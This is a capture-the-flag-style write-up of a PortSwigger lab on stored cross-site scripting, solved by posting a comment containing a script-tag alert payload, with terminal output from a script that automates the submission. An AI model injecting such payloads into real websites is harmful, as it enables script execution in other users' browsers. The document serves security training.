# Lab: Stored XSS into HTML context with nothing encoded

### Instructions

This lab contains a stored cross-site scripting vulnerability in the comment functionality.

To solve this lab, submit a comment that calls the `alert` function when the blog post is viewed. 

### Solution

Looking at the site we find we can leave comments on blog posts.

We can make a comment and in the body include the following XSS script to trigger an alert"

```html
<script>alert('XSS');</script>	
```

Once this is saved the alert is triggered and the lab is solved.

See `xss_02.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_02_stored_xss_into_html_context_with_nothing_encoded]
└─$ python xss_02.py https://0afd00eb03e530e2828688db00ef0091.web-security-academy.net/
[*] Performing stored XSS to trigger an alert
[+] Payload is: <script>alert('XSS');</script>
[+] Lab solved!
```